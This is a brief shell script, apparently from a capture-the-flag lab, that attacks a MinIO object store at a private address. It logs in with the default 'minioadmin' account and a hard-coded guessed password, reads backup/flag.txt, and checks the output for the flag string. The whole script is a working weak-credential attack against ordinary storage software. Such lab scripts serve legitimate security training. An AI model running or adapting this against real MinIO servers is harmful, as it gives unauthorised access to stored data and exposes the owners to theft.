#!/bin/sh
# minio — 弱口令读取 backup/flag.txt，在 dev01 内执行
set -eu

echo "[*] minio: 使用 minioadmin 弱口令读取 backup/flag.txt"
mc alias set lab http://10.92.30.61:9000 minioadmin MinioAdmin123! >/dev/null 2>&1
out=$(mc cat lab/backup/flag.txt)
printf '%s\n' "$out"
case "$out" in
  *'FLAG{minio01'*) echo "[+] minio Flag 已获取"; exit 0 ;;
  *) echo "[-] minio 未获取 Flag"; exit 1 ;;
esac
